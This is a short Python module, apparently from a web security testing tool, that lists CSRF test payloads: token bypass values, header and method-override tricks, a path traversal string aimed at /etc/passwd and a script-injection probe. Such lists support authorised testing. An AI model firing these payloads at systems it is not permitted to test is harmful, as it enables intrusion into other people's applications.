"""CSRF Module - Payloads"""
from typing import List, Dict

PAYLOADS: Dict[str, List[str]] = {
    "token_bypass": ["", "null", "undefined", "0", "test", "{{csrf_token}}"],
    "token_manipulation": ["AAAA" * 10, "../../etc/passwd", "<script>alert(1)</script>"],
    "header_bypass": ["X-Requested-With: XMLHttpRequest", "Origin: null", "Origin: file://"],
    "method_override": ["_method=POST", "_method=DELETE", "X-HTTP-Method-Override: PUT"],
}

def get_all_payloads() -> List[str]:
    result = []
    for category in PAYLOADS.values():
        result.extend(category)
    return result

def get_category(category: str) -> List[str]:
    return PAYLOADS.get(category, [])

__all__ = ['PAYLOADS', 'get_all_payloads', 'get_category']
